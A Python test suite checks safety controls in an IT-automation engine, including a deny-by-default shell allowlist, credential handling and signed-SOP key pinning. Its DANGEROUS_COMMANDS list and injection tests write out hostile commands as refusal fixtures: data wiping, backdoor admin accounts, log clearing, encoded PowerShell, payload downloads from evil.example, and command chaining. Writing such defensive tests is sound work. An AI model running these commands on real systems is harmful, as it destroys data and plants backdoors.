"""Step 4a engine safety fixes: ELONE_ENV, real shell off, deny-by-default shell_exec,
no SYSTEM elevation, no CSV passwords, real approvers only, pinned Hub key, startup checks."""

import csv
import importlib.util
import inspect
import subprocess
import sys
from datetime import datetime, timedelta
from pathlib import Path

import pytest
from fastapi import HTTPException
from pydantic import SecretStr

from agents.a2_planning.bindings import BindingRegistry, UnapprovedStepBindingError, compute_binding_hash
from agents.a2_planning.planner import DeterministicPlanner
from contracts.adapters import ShellExecInput
from contracts.canonical import compute_canonical_hash
from contracts.issue import Issue, IssuePriorityEnum, IssueSourceEnum
from contracts.plan import StepBinding
from contracts.sop import SOPClassificationEnum, SOPReference, SOPStatusEnum, SignedSOPPayload
from execution_tools import ssh_executor, winrm_executor
from hub_client import md_loader
from hub_client.client import HubClient
from hub_client.crypto import CryptographicVerificationError, generate_ed25519_keypair, sign_canonical_payload
from hub_client.mock_hub import MockHubService
from shared import asset_lookup
from shared.environment import (
    DevOnlyFeatureError,
    EngineEnvironment,
    EnvironmentConfigError,
    StartupFlags,
    UnsafeStartupError,
    assert_startup_safe,
    current_env,
    hub_public_key_configured,
    is_dev,
    require_dev,
)
from tools.adapters.base import AdapterError
from tools.adapters.mock import build_mock_registry
from tools.adapters.real.shell_exec import RealShellExec
from tools.adapters.shell_common import SHELL_COMMAND_ALLOWLIST, render_and_validate_shell_command
from tools.credentials.broker import CredentialKindEnum, StepCredential
from tools.credentials.dev_file import DevCredentialsError, dev_credentials_for_host

REPO_ROOT = Path(__file__).resolve().parents[2]
TENANT = "tenant-northwind"


@pytest.fixture(autouse=True)
def _clean_env(monkeypatch):
    for name in ("ELONE_ENV", "ELONE_HUB_PUBLIC_KEY", "ELONE_HUB_KEY_ID", "ELONE_DEV_CREDENTIALS_FILE",
                 "ELONE_ALLOW_UNSAFE_LEGACY"):
        monkeypatch.delenv(name, raising=False)


def _shell(template, **params):
    return render_and_validate_shell_command(
        ShellExecInput(target_host="PRN-SRV-01", command_template=template, shell="powershell", resolved_params=params)
    )


# ---------------------------------------------------------------------------
# 1. ELONE_ENV
# ---------------------------------------------------------------------------

def test_env_defaults_to_dev_and_accepts_known_values(monkeypatch):
    assert current_env() == EngineEnvironment.DEV and is_dev()
    monkeypatch.setenv("ELONE_ENV", "  ")
    assert current_env() == EngineEnvironment.DEV
    for value in ("dev", "UAT", "Prod"):
        monkeypatch.setenv("ELONE_ENV", value)
        assert current_env().value == value.lower()


@pytest.mark.parametrize("value", ["production", "staging", "test", "dev1"])
def test_unknown_env_is_refused(monkeypatch, value):
    monkeypatch.setenv("ELONE_ENV", value)
    with pytest.raises(EnvironmentConfigError, match="not a known environment"):
        current_env()
    with pytest.raises(EnvironmentConfigError):
        assert_startup_safe(StartupFlags())


@pytest.mark.parametrize("env", ["uat", "prod"])
def test_require_dev_refuses_outside_dev(monkeypatch, env):
    require_dev("anything")
    monkeypatch.setenv("ELONE_ENV", env)
    assert not is_dev()
    with pytest.raises(DevOnlyFeatureError, match=f"ELONE_ENV={env}"):
        require_dev("Widget")


# ---------------------------------------------------------------------------
# 2. Real shell off by default; deny-by-default shell_exec
# ---------------------------------------------------------------------------

def _load_console_module():
    spec = importlib.util.spec_from_file_location("run_full_console_under_test", REPO_ROOT / "scripts" / "run_full_console.py")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def test_console_has_real_shell_flag_and_no_mock_shell_flag():
    source = (REPO_ROOT / "scripts" / "run_full_console.py").read_text(encoding="utf-8")
    assert '"--real-shell"' in source
    assert "--mock-shell" not in source
    assert "real_shell = not args" not in source


@pytest.mark.parametrize("env", ["uat", "prod"])
def test_real_shell_exec_cannot_be_constructed_outside_dev(monkeypatch, env):
    monkeypatch.setenv("ELONE_ENV", env)
    with pytest.raises(DevOnlyFeatureError):
        RealShellExec(winrm_runner=lambda **kw: {"exit_code": 0})


@pytest.mark.parametrize("env", ["uat", "prod"])
def test_real_shell_exec_cannot_be_registered_or_called_outside_dev(monkeypatch, env):
    adapter = RealShellExec(winrm_runner=lambda **kw: {"exit_code": 0, "stdout": "x"})
    registry, _ = build_mock_registry(hang_seconds=0.01)
    monkeypatch.setenv("ELONE_ENV", env)
    with pytest.raises(DevOnlyFeatureError):
        registry.register_adapter(adapter, granted_scopes={"shell.read"})
    with pytest.raises(DevOnlyFeatureError):
        adapter.call("run_readonly", {"target_host": "localhost", "command_template": "hostname", "shell": "powershell"})


DANGEROUS_COMMANDS = [
    # Destructive commands from the task list, with case and spacing variants
    "Remove-Item C:\\Windows -Recurse -Force",
    "REMOVE-ITEM C:\\data",
    "ReMoVe-ItEm   -Path C:\\data",
    "del /f /q C:\\data\\x.txt",
    "rm -rf /",
    "rmdir /s /q C:\\data",
    "format C: /q",
    "diskpart",
    "cipher /w:C:\\",
    "bcdedit /set default safeboot minimal",
    'reg delete "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\Code.exe" /v Debugger /f',
    "reg    add HKLM\\Software\\Evil /v x /d y",
    "net user hacker Secret1 /add",
    "net localgroup administrators hacker /add",
    "Stop-Computer -Force",
    "Restart-Computer",
    "  shutdown   /s /t 0",
    "Set-ExecutionPolicy Unrestricted",
    "sc delete Spooler",
    "wmic process where name=x delete",
    "takeown /f C:\\Windows\\System32",
    "icacls C:\\data /grant Everyone:F",
    "Clear-EventLog -LogName Security",
    "wevtutil cl Security",
    # Encoded commands and Invoke-Expression
    "powershell -EncodedCommand SGVsbG8=",
    "powershell -enc SGVsbG8=",
    "pwsh -e SGVsbG8=",
    "hostname -EncodedCommand SGVsbG8=",
    "Invoke-Expression calc",
    "iex(whoami)",
    # Downloads
    "Invoke-WebRequest http://evil.example/x.exe -OutFile x.exe",
    "curl http://evil.example/x.sh",
    "wget http://evil.example/x",
    "certutil -urlcache -split -f http://evil.example/x.exe x.exe",
    "bitsadmin /transfer job http://evil.example/x C:\\x",
    # Chaining, substitution, redirection, newline
    "hostname; Remove-Item C:\\x",
    "hostname && whoami",
    "hostname || shutdown /r",
    "ipconfig | Out-File x",
    "hostname & calc",
    "nslookup `whoami`",
    "nslookup $(whoami)",
    "ipconfig > C:\\x.txt",
    "hostname < input.txt",
    "hostname\nRemove-Item x",
    "hostname\r\nshutdown /s",
    # Quoting and escaping tricks
    '"Remove-Item" C:\\x',
    "'del' C:\\x",
    're"g" delete HKLM\\x /f',
    's"hut"down /s',
    "r^m -rf /",
    "cmd /c hostname",
    # Allowed names with arguments outside their pattern, and state changes via shell
    'tasklist /FI "IMAGENAME eq Code.exe" /S other-host',
    'reg query "HKLM\\SAM\\SAM"',
    "Restart-Service -Name Spooler -Force",
    "gpupdate /force",
    "Get-Service -Name Spooler -ComputerName x",
    "echo hello",
    "",
]


@pytest.mark.parametrize("command", DANGEROUS_COMMANDS)
def test_dangerous_shell_commands_are_refused(command):
    if not command:
        with pytest.raises(Exception):
            _shell(command)
        return
    with pytest.raises(AdapterError) as err:
        _shell(command)
    assert err.value.code in {"SHELL_COMMAND_DENIED", "SHELL_COMMAND_NOT_ALLOWLISTED"}


def test_at_least_thirty_dangerous_commands_are_covered():
    assert len([c for c in DANGEROUS_COMMANDS if c]) >= 30


@pytest.mark.parametrize("command", [
    "hostname",
    "ipconfig",
    "ipconfig /all",
    'nslookup "PRN-SRV-01"',
    "nslookup rd-srv-01.northwind.internal",
    'Test-Connection "WKS-101" -Count 1',
    "ping -n 1 PRN-SRV-01",
    "tracert PRN-SRV-01",
    'tasklist /FI "IMAGENAME eq Code.exe"',
    'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\Code.exe" /v Debugger',
    'Get-Service -Name "Spooler"',
    "Get-EventLog -LogName System -Newest 20",
    "uptime",
])
def test_allowlisted_read_only_commands_pass(command):
    assert _shell(command) == command


def test_allowlist_lives_in_one_place_and_is_read_only():
    assert set(SHELL_COMMAND_ALLOWLIST) == {
        "hostname", "ipconfig", "nslookup", "ping", "test-connection", "tracert",
        "tasklist", "reg", "get-service", "get-eventlog", "uptime",
    }
    assert "restart-service" not in SHELL_COMMAND_ALLOWLIST


@pytest.mark.parametrize("value", ['Code.exe" /S evil', "x'y", "a$b", "%COMSPEC%", "a(b)", "Code.exe\nshutdown"])
def test_template_parameters_cannot_break_out(value):
    with pytest.raises(AdapterError) as err:
        _shell('tasklist /FI "IMAGENAME eq {{entities.executable}}"', executable=value)
    assert err.value.code == "UNSAFE_COMMAND_PARAMETER"


def test_unresolved_placeholder_is_refused():
    with pytest.raises(AdapterError) as err:
        _shell('tasklist /FI "IMAGENAME eq {{entities.executable}}"')
    assert err.value.code == "SHELL_COMMAND_NOT_ALLOWLISTED"


def test_mock_shell_also_refuses_state_changes():
    registry, adapters = build_mock_registry(hang_seconds=0.01)
    res = registry.invoke("shell_exec", "run_mutating", {
        "target_host": "PRN-SRV-01", "command_template": "Restart-Service -Name Spooler -Force",
        "shell": "powershell", "resolved_params": {},
    })
    assert res.error_code == "SHELL_COMMAND_NOT_ALLOWLISTED"
    assert adapters["shell_exec"].executed_commands == []


# ---------------------------------------------------------------------------
# 3. No SYSTEM elevation
# ---------------------------------------------------------------------------

def _production_python_files():
    skip = {"venv", ".venv", "node_modules", "tests", ".git", "ui", "frontend"}
    for path in REPO_ROOT.rglob("*.py"):
        if not skip.intersection(path.relative_to(REPO_ROOT).parts):
            yield path


def test_no_code_path_builds_a_system_scheduled_task():
    offenders = []
    for path in _production_python_files():
        text = path.read_text(encoding="utf-8", errors="ignore").lower()
        for needle in ("register-scheduledtask", "new-scheduledtaskaction", "nt authority\\\\system", "nt authority\\system"):
            if needle in text:
                offenders.append(f"{path.relative_to(REPO_ROOT)}: {needle}")
    assert offenders == []


@pytest.mark.parametrize("module", [winrm_executor, ssh_executor])
def test_elevated_request_fails_clearly_without_running_anything(monkeypatch, module):
    started = []
    monkeypatch.setattr(module.subprocess, "run", lambda *a, **k: started.append(a))
    run = module.run_remote_command if module is winrm_executor else module.run_remote_ssh_command
    result = run("localhost", "chkdsk C:", elevated=True)
    assert result["success"] is False
    assert "needs a JEA endpoint with this capability" in result["stderr"]
    assert started == []


@pytest.mark.parametrize("module", [winrm_executor, ssh_executor])
def test_access_denied_is_not_retried_elevated(monkeypatch, module):
    calls = []

    def fake_run(cmd, **kwargs):
        calls.append(cmd)
        return subprocess.CompletedProcess(cmd, 5, stdout="", stderr="Access is denied.")

    monkeypatch.setattr(module.subprocess, "run", fake_run)
    run = module.run_remote_command if module is winrm_executor else module.run_remote_ssh_command
    result = run("localhost", "sfc /scannow")
    assert result["success"] is False
    assert "needs a JEA endpoint with this capability" in result["stderr"]
    assert len(calls) == 1  # No second, elevated attempt


@pytest.mark.parametrize("module", [winrm_executor, ssh_executor])
def test_remote_call_without_credentials_fails_closed(module):
    run = module.run_remote_command if module is winrm_executor else module.run_remote_ssh_command
    result = run("remote-host-not-local-01", "hostname")
    assert result["success"] is False and result["error"] == "CREDENTIAL_MISSING"
    source = inspect.getsource(module)
    assert "Password123" not in source and "WINRM_PASSWORD" not in source and "SSH_PASSWORD" not in source


# ---------------------------------------------------------------------------
# 4. No passwords from the CSV; vault or dev-only credentials file
# ---------------------------------------------------------------------------

def test_committed_asset_csv_has_no_password_column():
    for path in (REPO_ROOT / "device_assests").glob("*.csv"):
        with open(path, encoding="utf-8-sig") as handle:
            header = next(csv.reader(handle))
        assert not any("PASS" in column.upper() for column in header), path.name


def test_asset_lookup_returns_inventory_only_even_if_csv_has_passwords(tmp_path, monkeypatch):
    csv_path = tmp_path / "assets.csv"
    csv_path.write_text(
        "EMP_ID,EMP_NAME,EMP_MAIL,DV_ID,DV_OS,DV_IP,DV_USER,DV_PASS\n"
        "EL-077,Casey Test,casey@example.test,DV_77,Windows 11,WKS-177,svc_77,NotForUse-1\n",
        encoding="utf-8",
    )
    monkeypatch.setenv("ELONE_ASSET_CSV", str(csv_path))
    rows = asset_lookup.list_all_assets()
    assert rows and all("password" not in row for row in rows)
    assert all("NotForUse-1" not in str(value) for value in rows[0].values())
    found = asset_lookup.lookup_asset_by_identifier("WKS-177")
    assert found["hostname"] == "WKS-177" and "password" not in found
    assert not hasattr(asset_lookup, "lookup_credentials_for_host")


def _step_credential(username="svc_vault", secret="from-vault"):
    now = datetime.utcnow()
    return StepCredential(credential_id="CRD-0123456789ab", tool_name="shell_exec", operation="run_readonly",
                          issue_id="INC-4001", step_number=1, kind=CredentialKindEnum.PASSWORD,
                          username=username, secret=SecretStr(secret), issued_at=now,
                          expires_at=now + timedelta(minutes=5))


def test_real_shell_uses_vault_credential_from_broker():
    seen = []
    adapter = RealShellExec(winrm_runner=lambda **kw: (seen.append(kw), {"exit_code": 0, "stdout": "h"})[1])
    adapter.call("run_readonly", {"target_host": "WKS-101", "command_template": "hostname", "shell": "powershell"},
                 credential=_step_credential())
    assert seen[0]["username"] == "svc_vault" and seen[0]["password"] == "from-vault"


def test_real_shell_without_any_credential_passes_none():
    seen = []
    adapter = RealShellExec(winrm_runner=lambda **kw: (seen.append(kw), {"exit_code": 0, "stdout": "h"})[1])
    adapter.call("run_readonly", {"target_host": "WKS-101", "command_template": "hostname", "shell": "powershell"})
    assert seen[0]["username"] is None and seen[0]["password"] is None


def test_dev_credentials_file_outside_repo_is_used_in_dev(tmp_path, monkeypatch, caplog):
    creds = tmp_path / "dev-creds.json"
    creds.write_text('{"hosts": {"WKS-101": {"username": "dev_user", "password": "dev-pass-xyz"}}}', encoding="utf-8")
    monkeypatch.setenv("ELONE_DEV_CREDENTIALS_FILE", str(creds))
    username, password = dev_credentials_for_host("wks-101")
    assert username == "dev_user" and password.get_secret_value() == "dev-pass-xyz"
    assert dev_credentials_for_host("other-host") is None

    seen = []
    adapter = RealShellExec(winrm_runner=lambda **kw: (seen.append(kw), {"exit_code": 0, "stdout": "h"})[1])
    reply = adapter.call("run_readonly", {"target_host": "WKS-101", "command_template": "hostname", "shell": "powershell"})
    assert seen[0]["password"] == "dev-pass-xyz"
    assert "dev-pass-xyz" not in str(reply.output) and "dev-pass-xyz" not in caplog.text


@pytest.mark.parametrize("env", ["uat", "prod"])
def test_dev_credentials_file_refused_outside_dev(tmp_path, monkeypatch, env):
    creds = tmp_path / "dev-creds.json"
    creds.write_text('{"hosts": {}}', encoding="utf-8")
    monkeypatch.setenv("ELONE_DEV_CREDENTIALS_FILE", str(creds))
    monkeypatch.setenv("ELONE_ENV", env)
    with pytest.raises(DevOnlyFeatureError):
        dev_credentials_for_host("WKS-101")


def test_dev_credentials_file_inside_repo_or_malformed_is_refused(tmp_path, monkeypatch):
    monkeypatch.setenv("ELONE_DEV_CREDENTIALS_FILE", str(REPO_ROOT / "dev-creds.json"))
    with pytest.raises(DevCredentialsError, match="outside the repository"):
        dev_credentials_for_host("WKS-101")

    bad = tmp_path / "bad.json"
    for content in ("not json", '{"hosts": []}', '{"hosts": {"WKS-101": {"username": "u"}}}'):
        bad.write_text(content, encoding="utf-8")
        monkeypatch.setenv("ELONE_DEV_CREDENTIALS_FILE", str(bad))
        with pytest.raises(DevCredentialsError):
            dev_credentials_for_host("WKS-101")

    adapter = RealShellExec(winrm_runner=lambda **kw: {"exit_code": 0})
    with pytest.raises(AdapterError) as err:
        adapter.call("run_readonly", {"target_host": "WKS-101", "command_template": "hostname", "shell": "powershell"})
    assert err.value.code == "CREDENTIAL_UNAVAILABLE"


def test_token_credential_is_refused_for_shell():
    adapter = RealShellExec(winrm_runner=lambda **kw: {"exit_code": 0})
    token = _step_credential().model_copy(update={"kind": CredentialKindEnum.TOKEN})
    with pytest.raises(AdapterError) as err:
        adapter.call("run_readonly", {"target_host": "WKS-101", "command_template": "hostname", "shell": "powershell"},
                     credential=token)
    assert err.value.code == "CREDENTIAL_KIND_UNSUPPORTED"


# ---------------------------------------------------------------------------
# 5. Approvers must be real, never invented
# ---------------------------------------------------------------------------

_MD = """---
sop_id: SOP-SAFE-401
title: Host check
process_owner_approver: self-owner@example.test
security_reviewer_approver: self-reviewer@example.test
steps:
  - step_number: 1
    sop_step_description: Check hostname
    step_type: command
    command: hostname
---
"""
_APPROVERS = {"process_owner_approver": "owner.dev@example.test",
              "security_reviewer_approver": "reviewer.dev@example.test"}


def test_md_loader_has_no_default_approvers():
    for func in (md_loader.compile_markdown_sop, md_loader.load_markdown_directory):
        params = inspect.signature(func).parameters
        for name in ("process_owner_approver", "security_reviewer_approver"):
            assert params[name].default is inspect.Parameter.empty
    assert "northwind.com" not in inspect.getsource(md_loader)


def test_md_file_cannot_approve_itself(tmp_path):
    path = tmp_path / "SOP-SAFE-401.md"
    path.write_text(_MD, encoding="utf-8")
    compiled = md_loader.compile_markdown_sop(str(path), **_APPROVERS)
    approvers = {(b.process_owner_approver, b.security_reviewer_approver) for b in compiled.step_bindings}
    assert approvers == {("owner.dev@example.test", "reviewer.dev@example.test")}


@pytest.mark.parametrize("env", ["uat", "prod"])
def test_markdown_loading_is_dev_only(tmp_path, monkeypatch, env):
    path = tmp_path / "SOP-SAFE-401.md"
    path.write_text(_MD, encoding="utf-8")
    hub = MockHubService(include_pilot_sops=False)
    monkeypatch.setenv("ELONE_ENV", env)
    with pytest.raises(DevOnlyFeatureError):
        md_loader.compile_markdown_sop(str(path), **_APPROVERS)
    with pytest.raises(DevOnlyFeatureError):
        md_loader.load_markdown_directory(str(tmp_path), **_APPROVERS)
    with pytest.raises(DevOnlyFeatureError):
        hub.load_markdown_directory(str(tmp_path), **_APPROVERS)
    with pytest.raises(DevOnlyFeatureError):
        hub.load_markdown_file(str(path), **_APPROVERS)


def _binding(sop_id="SOP-SAFE-401", step=1):
    args = (sop_id, "1.0.0", step, "shell_exec", "run_readonly", [], "owner.dev@example.test", "reviewer.dev@example.test")
    return StepBinding(sop_id=sop_id, sop_version="1.0.0", step_number=step, tool_name="shell_exec",
                       operation="run_readonly", parameter_bindings=[],
                       process_owner_approver=args[6], security_reviewer_approver=args[7],
                       binding_hash=compute_binding_hash(*args))


def test_markdown_bindings_are_dev_only_in_the_registry(tmp_path, monkeypatch):
    path = tmp_path / "SOP-SAFE-401.md"
    path.write_text(_MD, encoding="utf-8")
    hub = MockHubService(include_pilot_sops=False)
    registry = BindingRegistry(register_defaults=False)
    hub.load_markdown_directory(str(tmp_path), binding_registry=registry, **_APPROVERS)
    assert registry.get("SOP-SAFE-401", "1.0.0", 1) is not None

    monkeypatch.setenv("ELONE_ENV", "prod")
    assert registry.get("SOP-SAFE-401", "1.0.0", 1) is None  # Refused, so planning stops
    with pytest.raises(UnapprovedStepBindingError, match="Dev-only binding"):
        registry.register(_binding(), dev_only=True)
    with pytest.raises(UnapprovedStepBindingError):
        hub.register_all_bindings(BindingRegistry(register_defaults=False))
    registry.register(_binding("SOP-REAL-402"))  # A non-dev binding is still accepted
    assert registry.get("SOP-REAL-402", "1.0.0", 1) is not None


@pytest.mark.parametrize("env", ["uat", "prod"])
def test_step_without_approved_binding_stops_planning_outside_dev(monkeypatch, env):
    monkeypatch.setenv("ELONE_ENV", env)
    registry = BindingRegistry()  # Pilot fixture bindings are dev-only: not registered here
    assert registry.get("SOP-WIN-014", "1.0.0", 1) is None
    body = {"sop_id": "SOP-WIN-014", "version": "1.0.0", "title": "Print Spooler Recovery",
            "steps": [{"step": 1, "title": "Inspect", "tool": "winrm_jea", "op": "get_service"}]}
    digest = compute_canonical_hash(body)
    sop = SignedSOPPayload(
        sop=SOPReference(sop_id="SOP-WIN-014", version="1.0.0", canonical_hash=digest, title="Print Spooler Recovery",
                         classification=SOPClassificationEnum.INTERNAL, tenant_id=TENANT),
        body_json=body, canonical_sha256=digest, ed25519_signature="0" * 128, key_id="hub-key-1",
        status=SOPStatusEnum.PUBLISHED, signed_at=datetime.utcnow(),
    )
    issue = Issue(issue_id="INC-2041", tenant_id=TENANT, source=IssueSourceEnum.MANUAL,
                  raw_text="Spooler stuck on WKS-102", customer_email="priya.nair@northwind.internal",
                  priority=IssuePriorityEnum.P3_MEDIUM, entities={"hostname": "WKS-102"})
    with pytest.raises(UnapprovedStepBindingError):
        DeterministicPlanner(registry=registry).build_plan(issue, sop)


# ---------------------------------------------------------------------------
# 6. Pinned Hub public key
# ---------------------------------------------------------------------------

_BODY = {"sop_id": "SOP-DB-021", "version": "1.0.0", "steps": [{"step": 1, "tool": "monitoring", "op": "check_sql"}]}


def _hub_response(signing_priv, signing_pub, key_id):
    digest = compute_canonical_hash(_BODY)
    return {
        "sop": {"sop_id": "SOP-DB-021", "version": "1.0.0", "canonical_hash": digest, "title": "Database Diagnostics",
                "classification": "INTERNAL", "tenant_id": TENANT},
        "body_json": _BODY, "canonical_sha256": digest,
        "ed25519_signature": sign_canonical_payload(signing_priv, _BODY),
        "public_key": signing_pub, "key_id": key_id, "status": "PUBLISHED",
    }


class _Token:
    def get_token(self):
        return "test-token"


def test_pinned_key_accepts_genuine_response():
    priv, pub = generate_ed25519_keypair()
    client = HubClient(token_manager=_Token(), hub_public_key=pub, hub_key_id="hub-key-7",
                       transport=lambda m, p, h, b: (200, _hub_response(priv, pub, "hub-key-7")))
    assert client.get_sop_by_id("SOP-DB-021", tenant_id=TENANT).key_id == "hub-key-7"


def test_response_signed_with_another_key_is_refused_even_if_it_carries_that_key():
    _, pinned_pub = generate_ed25519_keypair()
    fake_priv, fake_pub = generate_ed25519_keypair()
    client = HubClient(token_manager=_Token(), hub_public_key=pinned_pub, hub_key_id="hub-key-7",
                       transport=lambda m, p, h, b: (200, _hub_response(fake_priv, fake_pub, "hub-key-7")))
    with pytest.raises(CryptographicVerificationError):
        client.get_sop_by_id("SOP-DB-021", tenant_id=TENANT)


def test_wrong_key_id_is_refused():
    priv, pub = generate_ed25519_keypair()
    client = HubClient(token_manager=_Token(), hub_public_key=pub, hub_key_id="hub-key-7",
                       transport=lambda m, p, h, b: (200, _hub_response(priv, pub, "hub-key-8")))
    with pytest.raises(CryptographicVerificationError, match="HUB_KEY_ID_MISMATCH"):
        client.get_sop_by_id("SOP-DB-021", tenant_id=TENANT)


@pytest.mark.parametrize("pub_set,key_id_set", [(False, False), (True, False), (False, True)])
def test_no_configured_key_is_refused_before_calling_the_hub(pub_set, key_id_set):
    priv, pub = generate_ed25519_keypair()
    calls = []
    client = HubClient(token_manager=_Token(), hub_public_key=pub if pub_set else None,
                       hub_key_id="hub-key-7" if key_id_set else None,
                       transport=lambda m, p, h, b: (calls.append(p), (200, _hub_response(priv, pub, "hub-key-7")))[1])
    with pytest.raises(CryptographicVerificationError, match="HUB_KEY_NOT_CONFIGURED"):
        client.get_sop_by_id("SOP-DB-021", tenant_id=TENANT)
    assert calls == []


def test_key_comes_from_environment_and_no_fake_mtls_header(monkeypatch):
    priv, pub = generate_ed25519_keypair()
    monkeypatch.setenv("ELONE_HUB_PUBLIC_KEY", pub)
    monkeypatch.setenv("ELONE_HUB_KEY_ID", "hub-key-9")
    headers_seen = []

    def transport(method, path, headers, body):
        headers_seen.append(headers)
        return 200, _hub_response(priv, pub, "hub-key-9")

    client = HubClient(token_manager=_Token(), client_cert=("c.pem", "k.pem"), transport=transport)
    assert client.get_sop_by_id("SOP-DB-021", tenant_id=TENANT).key_id == "hub-key-9"
    assert "X-Client-Cert-Thumbprint" not in headers_seen[0]
    assert "public_key_hex" not in inspect.signature(HubClient.get_sop_by_id).parameters


def test_env_example_lists_empty_hub_key_settings():
    lines = (REPO_ROOT / ".env.example").read_text(encoding="utf-8").splitlines()
    assert "ELONE_HUB_PUBLIC_KEY=" in lines and "ELONE_HUB_KEY_ID=" in lines


# ---------------------------------------------------------------------------
# 7. Tests never start real shells (guard in tests/conftest.py)
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("argv", [["powershell.exe", "-Command", "hostname"], ["cmd", "/c", "hostname"],
                                  ["ssh", "host"], "pwsh -c hostname"])
def test_conftest_guard_blocks_real_shells(argv):
    with pytest.raises(RuntimeError, match="real shell"):
        subprocess.run(argv, capture_output=True)


def test_conftest_guard_blocks_winrm_and_ssh_sessions():
    import paramiko
    import winrm
    with pytest.raises(RuntimeError, match="WinRM or SSH"):
        winrm.Session("http://host:5985/wsman", auth=("u", "p"))
    with pytest.raises(RuntimeError, match="WinRM or SSH"):
        paramiko.SSHClient().connect("host")


def test_other_programs_still_run():
    done = subprocess.run([sys.executable, "-c", "print('ok')"], capture_output=True, text=True, timeout=30)
    assert done.stdout.strip() == "ok"


# ---------------------------------------------------------------------------
# 8. Startup checks for uat/prod (one test per check)
# ---------------------------------------------------------------------------

_CHECKS = [
    (StartupFlags(real_shell=True), "real shell"),
    (StartupFlags(markdown_sop_loading=True), "markdown SOP loading"),
    (StartupFlags(mock_hub=True), "mock Hub"),
    (StartupFlags(demo_tokens=True), "demo tokens or tokens.txt"),
    (StartupFlags(legacy_server=True), "legacy server.py"),
    (StartupFlags(hub_public_key_configured=False), "Hub public key is not configured"),
]


@pytest.mark.parametrize("env", ["uat", "prod"])
@pytest.mark.parametrize("flags,problem", _CHECKS, ids=[p for _, p in _CHECKS])
def test_startup_refused_outside_dev(monkeypatch, env, flags, problem):
    monkeypatch.setenv("ELONE_ENV", env)
    with pytest.raises(UnsafeStartupError) as err:
        assert_startup_safe(flags)
    assert any(problem in p for p in err.value.problems)
    assert len(err.value.problems) == 1


@pytest.mark.parametrize("flags,problem", _CHECKS, ids=[p for _, p in _CHECKS])
def test_startup_allowed_in_dev(flags, problem):
    assert assert_startup_safe(flags) == EngineEnvironment.DEV


def test_clean_startup_allowed_in_prod(monkeypatch):
    monkeypatch.setenv("ELONE_ENV", "prod")
    assert assert_startup_safe(StartupFlags()) == EngineEnvironment.PROD


def test_hub_key_configured_needs_both_settings(monkeypatch):
    assert not hub_public_key_configured()
    monkeypatch.setenv("ELONE_HUB_PUBLIC_KEY", "ab" * 32)
    assert not hub_public_key_configured()
    monkeypatch.setenv("ELONE_HUB_KEY_ID", "hub-key-1")
    assert hub_public_key_configured()


def test_console_launcher_refuses_to_start_in_prod(monkeypatch):
    console = _load_console_module()
    monkeypatch.setenv("ELONE_ENV", "prod")
    monkeypatch.setattr(sys, "argv", ["run_full_console.py", "--no-seed"])
    with pytest.raises(UnsafeStartupError) as err:
        console.main()
    assert any("mock Hub" in p for p in err.value.problems)
    assert any("demo tokens" in p for p in err.value.problems)


def test_console_real_shell_flag_refused_in_uat(monkeypatch):
    console = _load_console_module()
    monkeypatch.setenv("ELONE_ENV", "uat")
    monkeypatch.setattr(sys, "argv", ["run_full_console.py", "--real-shell"])
    with pytest.raises(UnsafeStartupError) as err:
        console.main()
    assert any("real shell" in p for p in err.value.problems)


def test_console_md_approvers_come_only_from_env(monkeypatch):
    console = _load_console_module()
    monkeypatch.delenv("ELONE_DEV_MD_PROCESS_OWNER", raising=False)
    monkeypatch.delenv("ELONE_DEV_MD_SECURITY_REVIEWER", raising=False)
    assert console._dev_md_approvers() is None
    monkeypatch.setenv("ELONE_DEV_MD_PROCESS_OWNER", "owner.dev@example.test")
    assert console._dev_md_approvers() is None
    monkeypatch.setenv("ELONE_DEV_MD_SECURITY_REVIEWER", "reviewer.dev@example.test")
    assert console._dev_md_approvers() == ("owner.dev@example.test", "reviewer.dev@example.test")


def test_api_app_refuses_prod_without_hub_key_or_with_tokens_file(monkeypatch, tmp_path):
    import api
    monkeypatch.setattr(api, "_DEMO_TOKENS_FILE", str(tmp_path / "tokens.txt"))
    monkeypatch.setenv("ELONE_ENV", "prod")
    with pytest.raises(UnsafeStartupError, match="Hub public key"):
        api.create_api_app()
    monkeypatch.setenv("ELONE_HUB_PUBLIC_KEY", "ab" * 32)
    monkeypatch.setenv("ELONE_HUB_KEY_ID", "hub-key-1")
    # Step 4b: prod also needs a valid real-Hub config (https URL, tenant, token from the vault).
    monkeypatch.delenv("ELONE_HUB_MODE", raising=False)
    monkeypatch.delenv("ELONE_HUB_TOKEN", raising=False)
    monkeypatch.setenv("ELONE_HUB_URL", "https://hub.example.test")
    monkeypatch.setenv("ELONE_TENANT_ID", "tn_example")
    monkeypatch.setenv("ELONE_HUB_TOKEN_VAULT_PATH", "secret/elone/hub-token")
    assert api.create_api_app() is not None
    (tmp_path / "tokens.txt").write_text("demo", encoding="utf-8")
    with pytest.raises(UnsafeStartupError, match="demo tokens"):
        api.create_api_app()


def test_legacy_server_routes_refused_outside_dev_even_if_enabled(monkeypatch):
    import server
    monkeypatch.setenv("ELONE_ALLOW_UNSAFE_LEGACY", "true")
    server._require_legacy_prototype_enabled()  # Allowed in dev when explicitly enabled
    monkeypatch.setenv("ELONE_ENV", "prod")
    with pytest.raises(HTTPException) as err:
        server._require_legacy_prototype_enabled()
    assert err.value.status_code == 410
    with pytest.raises(UnsafeStartupError, match="legacy server.py"):
        assert_startup_safe(StartupFlags(legacy_server=True))
